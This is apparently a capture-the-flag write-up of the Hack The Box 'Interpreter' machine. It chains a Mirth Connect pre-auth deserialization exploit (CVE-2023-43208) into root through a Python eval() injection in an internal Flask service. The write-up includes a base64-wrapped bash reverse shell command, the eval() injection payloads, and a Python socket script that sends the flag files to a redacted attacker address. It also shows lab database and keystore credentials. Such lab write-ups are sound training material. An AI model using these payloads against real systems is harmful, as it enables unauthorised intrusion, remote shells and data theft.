# Interpreter - HTB Machine Writeup

## Overview

Interpreter is a Linux machine running Mirth Connect, a healthcare data integration platform. The box involves exploiting a known pre-authentication remote code execution vulnerability to get an initial foothold, then discovering an internal Flask web app with a Python `eval()` injection to escalate straight to root.

## Recon

A quick nmap scan reveals three open ports:

```
PORT    STATE SERVICE
22/tcp  open  ssh        OpenSSH 9.2p1
80/tcp  open  http       Jetty (Mirth Connect Administrator)
443/tcp open  ssl/http   Jetty (Mirth Connect Administrator)
```

Both port 80 and 443 serve the **Mirth Connect Administrator** web interface. Hitting the API version endpoint tells us the exact version:

```bash
curl -sk https://[REDACTED]/api/server/version -H 'X-Requested-With: XMLHttpRequest'
# Returns: 4.4.0
```

Mirth Connect 4.4.0 — that's vulnerable to **CVE-2023-43208**, a pre-auth RCE through Java XStream deserialization. This is a well-documented vulnerability with public exploits.

## Foothold — CVE-2023-43208 (Mirth Connect Pre-Auth RCE)

CVE-2023-43208 is a bypass of an earlier patch (CVE-2023-37679). The exploit sends a crafted XML payload to the `/api/users` endpoint that abuses Java's XStream library to deserialize malicious objects, ultimately calling `Runtime.getRuntime().exec()`.

I grabbed the PoC from [jakabakos/CVE-2023-43208-mirth-connect-rce-poc](https://github.com/jakabakos/CVE-2023-43208-mirth-connect-rce-poc).

One gotcha: `Runtime.exec()` doesn't support shell pipes or redirection. So you can't just do `bash -i >& /dev/tcp/...`. The classic workaround is the base64 brace trick:

```bash
# Encode your reverse shell
echo 'bash -i >& /dev/tcp/[REDACTED]/9001 0>&1' | base64
# YmFzaCAtaSA+JiAvZGV2L3RjcC9bUkVEQUNURURdLzkwMDEgMD4mMQo=

# Fire the exploit
python3 CVE-2023-43208.py -u https://[REDACTED] \
  -c "bash -c {echo,YmFzaCAtaSA+JiAvZGV2L3RjcC9bUkVEQUNURURdLzkwMDEgMD4mMQo=}|{base64,-d}|{bash,-i}"
```

Shell as **mirth** — a service account that runs the Mirth Connect Java process.

## Enumeration as mirth

The mirth user can't read `user.txt` in `/home/sedric/`. Time to dig around.

### Mirth Connect Config

The Mirth properties file at `/usr/local/mirthconnect/conf/mirth.properties` is a goldmine:

```properties
database = mysql
database.url = jdbc:mariadb://localhost:3306/mc_bdd_prod
database.username = mirthdb
database.password = MirthPass123!

keystore.storepass = 5GbU5HGTOOgE
keystore.keypass = tAuJfQeXdnPw
```

### Database Recon

Using the MySQL creds to poke around the `mc_bdd_prod` database:

```sql
SELECT * FROM PERSON;
-- ID: 2, USERNAME: sedric

SELECT * FROM PERSON_PASSWORD;
-- PERSON_ID: 2, PASSWORD: u/+LBBOUnadiyFBsMOoIDPLbUR0rk59kEkPU17itdrVWA/kLMt3w+w==
```

So `sedric` is the only Mirth user. The password is PBKDF2-SHA256 hashed — not easily crackable. The DB password and keystore passwords don't work for SSH either.

### Internal Services

Checking listening ports reveals something interesting:

```
LISTEN 127.0.0.1:54321   (python3)
LISTEN 0.0.0.0:6661      (java - Mirth channel)
```

Port **54321** is an internal Flask/Werkzeug web server. Port **6661** is a Mirth channel listening for HL7 messages over TCP.

There's also a script running as **root**:

```
root  3576  /usr/bin/python3 /usr/local/bin/notif.py
```

The file `/usr/local/bin/notif.py` is owned by `root:sedric` with permissions `rwxr-x---`, so `mirth` can't read it.

### The Mirth Channel

The Mirth channel "INTERPRETER - HL7 TO XML TO NOTIFY" does the following:

1. Listens for HL7 messages on TCP port 6661 (MLLP framing)
2. Transforms HL7 fields into XML using MessageBuilder steps
3. POSTs the XML to `http://127.0.0.1:54321/addPatient`

I extracted the outbound XML template (it was base64-encoded in the channel config):

```xml
<patient>
  <timestamp></timestamp>
  <sender_app></sender_app>
  <id></id>
  <firstname></firstname>
  <lastname></lastname>
  <birth_date></birth_date>
  <gender></gender>
</patient>
```

## Privesc — Python eval() Injection

### Probing the Flask App

Since I can reach port 54321 from the mirth shell, I started sending XML to `/addPatient`. After figuring out the right field names and date format (`MM/DD/YYYY`), a valid request looks like:

```xml
<patient>
  <timestamp>20250101120000</timestamp>
  <sender_app>TEST</sender_app>
  <id>12345</id>
  <firstname>John</firstname>
  <lastname>Doe</lastname>
  <birth_date>01/01/1990</birth_date>
  <gender>M</gender>
</patient>
```

Response:
```
Patient John Doe (M), 36 years old, received from TEST at 20250101120000
```

Our input is reflected in the output. Time to test for injection.

### Discovering the eval()

Sending `{{config}}` as the firstname returned `{config}` — in Python, double curly braces `{{` escape to a literal `{` during string formatting. That means something is formatting our input.

Then I sent `{0}` as the firstname and got `0` back. Sending `{self}` returned:

```
[EVAL_ERROR] name 'self' is not defined
```

That's a **Python eval() error message**. The app is evaluating our input as Python code between the braces.

### Code Execution as Root

Testing with:

```
{__import__("os").popen("id").read()}
```

Returns:

```
Patient uid=0(root) gid=0(root) groups=0(root) Doe (M), 36 years old...
```

We have **root-level code execution** through the Flask app.

### The Vulnerable Code

After exfiltrating `notif.py`, the vulnerability is clear:

```python
def template(first, last, sender, ts, dob, gender):
    pattern = re.compile(r"^[a-zA-Z0-9._'\"(){}=+/]+$")
    for s in [first, last, sender, ts, dob, gender]:
        if not pattern.fullmatch(s):
            return "[INVALID_INPUT]"
    # ...
    template = f"Patient {first} {last} ({gender}), {{datetime.now().year - year_of_birth}} years old, received from {sender} at {ts}"
    try:
        return eval(f"f'''{template}'''")
    except Exception as e:
        return f"[EVAL_ERROR] {e}"
```

The app builds an f-string by embedding user input, then passes the whole thing to `eval()`. The input validation regex allows `{` and `}`, so we can inject arbitrary Python expressions that get evaluated.

### Grabbing the Flags

Direct command output with slashes or special characters gets caught by the input regex. The workaround is using `exec()` with a base64-encoded Python script that opens a socket back to us and sends the file contents directly:

```python
import os, socket
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(('[REDACTED]', 9004))
s.send(open('/home/sedric/user.txt').read().encode())
s.send(open('/root/root.txt').read().encode())
s.close()
```

Base64-encode that script, then inject:

```
{exec(__import__("base64").b64decode("...encoded script...").decode())}
```

Both flags come flying back over the socket.

```
user.txt: [REDACTED]
root.txt: [REDACTED]
```

## Summary

| Step | Vector | From → To |
|------|--------|-----------|
| Foothold | CVE-2023-43208 XStream deserialization on Mirth Connect 4.4.0 | Unauthenticated → mirth |
| Privesc | Python `eval()` injection in internal Flask app (`notif.py`) | mirth → root |

The box is a nice chain: a known CVE gets you in, then you have to discover an internal service, reverse-engineer the expected XML format from the Mirth channel config, and spot the `eval()` injection in the response behavior — all without being able to read the source code until after you've already exploited it.
